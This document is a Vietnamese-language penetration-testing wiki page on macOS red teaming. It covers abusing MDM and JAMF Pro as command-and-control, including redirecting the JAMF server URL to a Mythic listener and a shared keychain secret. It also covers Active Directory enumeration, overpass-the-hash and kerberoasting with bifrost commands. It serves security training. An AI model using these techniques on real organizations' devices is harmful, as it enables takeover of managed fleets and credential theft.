# <span class="translation-source-anchor" id="macos-red-teaming"></span>Đội đỏ trên macOS

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="abusing-mdms"></span>Khai thác MDM

- JAMF Pro: `jamf checkJSSConnection`
- Kandji

Nếu bạn xoay xở **xâm phạm thông tin đăng nhập quản trị viên** để truy cập nền tảng quản lý, bạn có thể **có khả năng xâm phạm tất cả máy tính** bằng cách phát tán mã độc lên các máy.

Để thực hiện hoạt động đội đỏ trong môi trường MacOS, bạn nên hiểu rõ cách thức hoạt động của các MDM:


{{#ref}}
macos-mdm/
{{#endref}}

### <span class="translation-source-anchor" id="using-mdm-as-a-c2"></span>Dùng MDM làm C2

MDM có quyền cài đặt, truy vấn hoặc xóa hồ sơ cấu hình, cài ứng dụng, tạo tài khoản quản trị viên cục bộ, đặt mật khẩu firmware, thay đổi khóa FileVault...

Để vận hành MDM của riêng mình, bạn cần **được nhà cung cấp ký CSR**; bạn có thể thử xin chữ ký này thông qua [**https://mdmcert.download/**](https://mdmcert.download/). Và để vận hành MDM của riêng mình cho các thiết bị Apple, bạn có thể dùng [**MicroMDM**](https://github.com/micromdm/micromdm).

Việc đăng ký MDM **không** tự động biến chứng chỉ TLS của máy chủ quản lý thành CA đáng tin cậy hoặc cấp danh tính ký ứng dụng. Nếu máy chủ sử dụng CA riêng, phải cung cấp chứng chỉ gốc và trung gian trong hồ sơ đăng ký hoặc một hồ sơ tin cậy riêng. Danh tính máy khách dùng để xác thực MDM là một chứng chỉ khác.<sup>[[7]](#references)</sup>

Hồ sơ đăng ký MDM đã tải xuống (`.mobileconfig`) phải được mở và phê duyệt trong **Cài đặt hệ thống → Cài đặt chung → Quản lý thiết bị**. Chỉ đặt hồ sơ đó trong tệp `.pkg` được cài đặt bằng quyền root hoặc trong tệp ZIP mở bằng Safari sẽ không âm thầm đăng ký một máy Mac đời mới. Xem [cách hoạt động của hồ sơ cấu hình](../macos-auto-start-locations.md#configuration-profiles-mobileconfig).<sup>[[8]](#references)</sup>

Đăng ký thiết bị tự động trong Trợ lý thiết lập là một quy trình riêng. Xem [đăng ký trái phép thiết bị của tổ chức khác](macos-mdm/enrolling-devices-in-other-organisations.md) để biết các điều kiện tiên quyết khác biệt.<sup>[[9]](#references)</sup>

**Đặc vụ Orthrus của Mythic** sử dụng kỹ thuật này.

### <span class="translation-source-anchor" id="deploying-a-package-through-a-controlled-mdm"></span>Triển khai gói thông qua MDM do bạn kiểm soát

Trên **máy Mac được giám sát chạy macOS 26 trở lên**, quyền kiểm soát dịch vụ MDM cho phép khai báo `com.apple.configuration.package` trong phạm vi hệ thống.<sup>[[10]](#references)</sup> Gói phải có chữ ký mà thiết bị có thể xác minh, nhưng ứng dụng bên trong không cần chữ ký Developer ID riêng: Gatekeeper không kiểm tra các ứng dụng được cài đặt thông qua quản lý thiết bị.<sup>[[11]](#references)</sup> Chỉ riêng chứng chỉ TLS đáng tin cậy của máy chủ không cung cấp cho người vận hành khóa riêng tư hoặc quyền sử dụng khóa để ký cần thiết cho chữ ký gói đó.<sup>[[11]](#references)[[12]](#references)</sup>

Tạo một gói thử nghiệm đã ký, tính giá trị băm của gói, rồi công bố cả gói lẫn tệp plist `ManifestURL` qua HTTPS. Tệp kê khai cần một tài sản `software-package` có URL và SHA-256, cùng với `bundle-identifier` và `bundle-version` duy nhất.<sup>[[11]](#references)</sup> Sau đó gửi một khai báo gói có URL tệp kê khai đó và đặt `InstallBehavior.Install` thành `Required`; kiểm tra mục trạng thái `package.list` để biết quá trình cài đặt hoặc lỗi.<sup>[[10]](#references)[[11]](#references)</sup>

```bash
pkgbuild --component ./Test.app --install-location /Applications --sign "Package Signing Certificate" ./Test.pkg
shasum -a 256 ./Test.pkg
```

Một khai báo cài đặt bắt buộc tối giản, được gửi qua dịch vụ MDM, trông như sau (thay URL và cả hai UUID).<sup>[[10]](#references)</sup>

```json
{
  "Type": "com.apple.configuration.package",
  "Identifier": "11111111-1111-4111-8111-111111111111",
  "ServerToken": "22222222-2222-4222-8222-222222222222",
  "Payload": {
    "ManifestURL": "https://mdm.example.org/TestPackage.plist",
    "InstallBehavior": {"Install": "Required"}
  }
}
```

### <span class="translation-source-anchor" id="abusing-jamf-pro"></span>Lạm dụng JAMF PRO

JAMF có thể chạy **tập lệnh tùy chỉnh** (tập lệnh do quản trị viên hệ thống phát triển), **tải trọng gốc** (tạo tài khoản cục bộ, đặt mật khẩu EFI, giám sát tệp/quy trình...) và **MDM** (cấu hình thiết bị, chứng chỉ thiết bị...).<sup>[[5]](#references)</sup>

#### <span class="translation-source-anchor" id="jamf-self-enrolment"></span>Tự đăng ký JAMF

Truy cập một trang như `https://<company-name>.jamfcloud.com/enroll/` để xem họ có bật **tính năng tự đăng ký** hay không. Nếu có, trang này có thể **yêu cầu thông tin đăng nhập để truy cập**.

Bạn có thể dùng tập lệnh [**JamfSniper.py**](https://github.com/WithSecureLabs/Jamf-Attack-Toolkit/blob/master/JamfSniper.py) để thực hiện tấn công phun mật khẩu.

Ngoài ra, sau khi tìm được thông tin đăng nhập hợp lệ, bạn có thể dò mật khẩu vét cạn đối với các tên người dùng khác bằng biểu mẫu sau:

![Lạm dụng JAMF PRO - Tự đăng ký JAMF: Ngoài ra, sau khi tìm được thông tin đăng nhập hợp lệ, bạn có thể dò mật khẩu vét cạn đối với các tên người dùng khác bằng biểu mẫu sau](<../../images/image (107).png>)

#### <span class="translation-source-anchor" id="jamf-device-authentication"></span>Xác thực thiết bị JAMF

<figure><img src="../../images/image (167).png" alt=""><figcaption></figcaption></figure>

Tệp nhị phân **`jamf`** chứa bí mật dùng để mở chuỗi khóa. Vào thời điểm phát hiện, bí mật này được **chia sẻ** giữa tất cả mọi người và có giá trị là: **`jk23ucnq91jfu9aj`**.<sup>[[5]](#references)</sup>\
Ngoài ra, jamf **duy trì hoạt động** dưới dạng **LaunchDaemon** tại **`/Library/LaunchAgents/com.jamf.management.agent.plist`**

#### <span class="translation-source-anchor" id="jamf-device-takeover"></span>Chiếm quyền thiết bị JAMF

**URL** **JSS** (Jamf Software Server) mà **`jamf`** sẽ sử dụng nằm trong **`/Library/Preferences/com.jamfsoftware.jamf.plist`**.\
Tệp này về cơ bản chứa URL:

```bash
plutil -convert xml1 -o - /Library/Preferences/com.jamfsoftware.jamf.plist

[...]
	<key>is_virtual_machine</key>
	<false/>
	<key>jss_url</key>
	<string>https://subdomain-company.jamfcloud.com/</string>
	<key>last_management_framework_change_id</key>
	<integer>4</integer>
[...]
```

Vì vậy, kẻ tấn công có thể thả một gói độc hại (`pkg`) để **ghi đè tệp này** khi được cài đặt, đặt **URL thành trình lắng nghe C2 của Mythic từ một tác nhân Typhon** , qua đó có thể lạm dụng JAMF làm C2.

```bash
# After changing the URL you could wait for it to be reloaded or execute:
sudo jamf policy -id 0

# TODO: There is an ID, maybe it's possible to have the real jamf connection and another one to the C2
```

#### <span class="translation-source-anchor" id="jamf-impersonation"></span>Mạo danh JAMF

Để **mạo danh giao tiếp** giữa thiết bị và JMF, bạn cần:

- **UUID** của thiết bị: `ioreg -d2 -c IOPlatformExpertDevice | awk -F" '/IOPlatformUUID/{print $(NF-1)}'`
- **Chuỗi khóa JAMF** từ: `/Library/Application\ Support/Jamf/JAMF.keychain`, trong đó chứa chứng chỉ thiết bị

Với thông tin này, **tạo một máy ảo** với **UUID** phần cứng **bị đánh cắp** và **tắt SIP**, thả **chuỗi khóa JAMF,** **gắn hook** vào **tác nhân** Jamf và đánh cắp thông tin của nó.

#### <span class="translation-source-anchor" id="secrets-stealing"></span>Đánh cắp bí mật

<figure><img src="../../images/image (1025).png" alt=""><figcaption><p>a</p></figcaption></figure>

Bạn cũng có thể theo dõi vị trí `/Library/Application Support/Jamf/tmp/` để tìm các **tập lệnh tùy chỉnh** mà quản trị viên có thể muốn chạy qua Jamf, vì chúng được **đưa vào đây, thực thi rồi xóa**. Những tập lệnh này **có thể chứa thông tin đăng nhập**.

Tuy nhiên, **thông tin xác thực** có thể được truyền cho các tập lệnh này dưới dạng **tham số**, vì vậy bạn cần theo dõi `ps aux | grep -i jamf` (ngay cả khi không phải người dùng root).

Tập lệnh [**JamfExplorer.py**](https://github.com/WithSecureLabs/Jamf-Attack-Toolkit/blob/master/JamfExplorer.py) có thể theo dõi các tệp mới được thêm vào và các đối số mới của tiến trình.

### <span class="translation-source-anchor" id="macos-remote-access"></span>Truy cập từ xa trên macOS

Và cả về các **giao thức** **mạng** "đặc biệt" của **MacOS** :


{{#ref}}
../macos-security-and-privilege-escalation/macos-protocols.md
{{#endref}}

## Active Directory

Đôi khi bạn sẽ thấy **máy tính MacOS được kết nối với AD**. Trong trường hợp này, hãy thử **liệt kê** Active Directory như cách bạn vẫn thường làm. Tham khảo **hướng dẫn** trên các trang sau:


{{#ref}}
../../network-services-pentesting/pentesting-ldap.md
{{#endref}}


{{#ref}}
../../windows-hardening/active-directory-methodology/
{{#endref}}


{{#ref}}
../../network-services-pentesting/pentesting-kerberos-88/
{{#endref}}

Một số **công cụ MacOS cục bộ** cũng có thể hữu ích là `dscl`:

```bash
dscl "/Active Directory/[Domain]/All Domains" ls /
```

Ngoài ra còn có một số công cụ dành cho MacOS để tự động liệt kê AD và khám phá kerberos:

- [**Machound**](https://github.com/XMCyber/MacHound): MacHound là tiện ích mở rộng của công cụ kiểm tra Bloodhound, cho phép thu thập và đưa vào hệ thống dữ liệu các mối quan hệ Active Directory trên máy chủ MacOS.<sup>[[2]](#references)</sup>
- [**Bifrost**](https://github.com/its-a-feature/bifrost): Bifrost là một dự án Objective-C được thiết kế để tương tác với các API Heimdal krb5 trên macOS. Mục tiêu của dự án là cho phép kiểm thử bảo mật Kerberos trên các thiết bị macOS hiệu quả hơn bằng cách sử dụng các API gốc mà không cần bất kỳ khung phần mềm hay gói nào khác trên máy đích.
- [**Orchard**](https://github.com/its-a-feature/Orchard): Công cụ JavaScript for Automation (JXA) dùng để liệt kê Active Directory.

### <span class="translation-source-anchor" id="domain-information"></span>Thông tin miền

```bash
echo show com.apple.opendirectoryd.ActiveDirectory | scutil
```

### <span class="translation-source-anchor" id="users"></span>Người dùng

Có ba loại người dùng MacOS:

- **Người dùng cục bộ** — Được quản lý bởi dịch vụ OpenDirectory cục bộ, họ không kết nối với Active Directory theo bất kỳ cách nào.
- **Người dùng mạng** — Người dùng Active Directory tạm thời, cần kết nối với máy chủ DC để xác thực.
- **Người dùng di động** — Người dùng Active Directory có bản sao lưu cục bộ cho thông tin xác thực và tệp của họ.

Thông tin cục bộ về người dùng và nhóm được lưu trong thư mục _/var/db/dslocal/nodes/Default._\
Ví dụ: thông tin về người dùng có tên _mark_ được lưu trong _/var/db/dslocal/nodes/Default/users/mark.plist_ , còn thông tin về nhóm _admin_ được lưu trong _/var/db/dslocal/nodes/Default/groups/admin.plist_.

Ngoài việc sử dụng các quan hệ HasSession và AdminTo, **MacHound bổ sung ba quan hệ mới** vào cơ sở dữ liệu Bloodhound:<sup>[[2]](#references)</sup>

- **CanSSH** - thực thể được phép SSH đến máy chủ
- **CanVNC** - thực thể được phép VNC đến máy chủ
- **CanAE** - thực thể được phép thực thi tập lệnh AppleEvent trên máy chủ

```bash
#User enumeration
dscl . ls /Users
dscl . read /Users/[username]
dscl "/Active Directory/TEST/All Domains" ls /Users
dscl "/Active Directory/TEST/All Domains" read /Users/[username]
dscacheutil -q user

#Computer enumeration
dscl "/Active Directory/TEST/All Domains" ls /Computers
dscl "/Active Directory/TEST/All Domains" read "/Computers/[compname]$"

#Group enumeration
dscl . ls /Groups
dscl . read "/Groups/[groupname]"
dscl "/Active Directory/TEST/All Domains" ls /Groups
dscl "/Active Directory/TEST/All Domains" read "/Groups/[groupname]"

#Domain Information
dsconfigad -show
```

Thêm thông tin tại [https://its-a-feature.github.io/posts/2018/01/Active-Directory-Discovery-with-a-Mac/](https://its-a-feature.github.io/posts/2018/01/Active-Directory-Discovery-with-a-Mac/)<sup>[[3]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="computer-password"></span>Mật khẩu Computer$

Lấy mật khẩu bằng cách:

```bash
bifrost --action askhash --username [name] --password [password] --domain [domain]
```

Có thể truy cập mật khẩu **`Computer$`** trong chuỗi khóa Hệ thống.

### <span class="translation-source-anchor" id="over-pass-the-hash"></span>Vượt qua Pass-the-Hash

Lấy TGT cho một người dùng và dịch vụ cụ thể:

```bash
bifrost --action asktgt --username [user] --domain [domain.com] \
       --hash [hash] --enctype [enctype] --keytab [/path/to/keytab]
```

Sau khi lấy được TGT, có thể chèn nó vào phiên hiện tại bằng cách:

```bash
bifrost --action asktgt --username test_lab_admin \
       --hash CF59D3256B62EE655F6430B0F80701EE05A0885B8B52E9C2480154AFA62E78 \
       --enctype aes256 --domain test.lab.local
```

### Kerberoasting

```bash
bifrost --action asktgs --spn [service] --domain [domain.com] \
       --username [user] --hash [hash] --enctype [enctype]
```

Với các vé dịch vụ đã lấy được, có thể thử truy cập các thư mục chia sẻ trên máy tính khác:

```bash
smbutil view //computer.fqdn
mount -t smbfs //server/folder /local/mount/point
```

## <span class="translation-source-anchor" id="accessing-the-keychain"></span>Truy cập chuỗi khóa

Chuỗi khóa rất có thể chứa thông tin nhạy cảm; nếu truy cập mà không tạo lời nhắc, thông tin đó có thể giúp thúc đẩy một cuộc diễn tập red team:


{{#ref}}
macos-keychain.md
{{#endref}}

## <span class="translation-source-anchor" id="external-services"></span>Dịch vụ bên ngoài

Hoạt động red team trên macOS khác với hoạt động red team thông thường trên Windows vì thường thì **macOS được tích hợp trực tiếp với nhiều nền tảng bên ngoài**. Một cấu hình phổ biến của macOS là truy cập máy tính bằng **thông tin đăng nhập được đồng bộ qua OneLogin, và truy cập một số dịch vụ bên ngoài** (như GitHub, AWS...) thông qua OneLogin.

## <span class="translation-source-anchor" id="misc-red-team-techniques"></span>Các kỹ thuật red team khác

### Safari

Khi tải tệp xuống bằng Safari, nếu đó là tệp “an toàn”, tệp sẽ được **tự động mở**. Ví dụ, nếu bạn **tải tệp zip xuống**, tệp sẽ tự động được giải nén:<sup>[[1]](#references)</sup>

<figure><img src="../../images/image (226).png" alt=""><figcaption></figcaption></figure>



## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Gone Apple Pickin': Hoạt động red team trong môi trường macOS năm 2021 - Cedric Owens (DEF CON 29)](https://www.youtube.com/watch?v=IiMladUbL6E)
- [2] [Giới thiệu MacHound: Giải pháp cho các cuộc tấn công dựa trên Active Directory trên macOS](https://medium.com/xm-cyber/introducing-machound-a-solution-to-macos-active-directory-based-attacks-2a425f0a22b6)
- [3] [its-a-feature - Các lệnh liệt kê miền (tương đương dscl / net / ldapsearch)](https://gist.github.com/its-a-feature/1a34f597fb30985a2742bb16116e74e0)
- [4] [Hãy đến với Mặt tối, nơi có Táo: Biến việc quản lý macOS thành công cụ độc hại](https://www.youtube.com/watch?v=pOQOh07eMxY)
- [5] [OBTS v3.0: “Góc nhìn của kẻ tấn công về cấu hình Jamf” - Luke Roberts / Calum Hall](https://www.youtube.com/watch?v=ju1IYWUv4ZA)
- [6] [Khám phá Active Directory bằng máy Mac - its-a-feature](https://its-a-feature.github.io/posts/2018/01/Active-Directory-Discovery-with-a-Mac/)
- [7] [Apple — Quản lý chứng chỉ cho dịch vụ và thiết bị quản lý thiết bị](https://developer.apple.com/documentation/devicemanagement/managing-certificates-for-device-management-services-and-devices)
- [8] [Apple — Sử dụng cấu hình hồ sơ trên máy Mac](https://support.apple.com/en-gb/guide/mac-help/mh35561/mac)
- [9] [Apple — Triển khai hồ sơ đăng ký quản lý thiết bị](https://developer.apple.com/documentation/devicemanagement/deploying-device-management-enrollment-profiles)
- [10] [Apple — Khai báo gói](https://developer.apple.com/documentation/devicemanagement/package)
- [11] [Apple — Cài đặt gói](https://developer.apple.com/documentation/devicemanagement/installing-packages)
- [12] [Apple — Danh tính](https://developer.apple.com/documentation/security/identities)
{{#include ../../banners/hacktricks-training.md}}
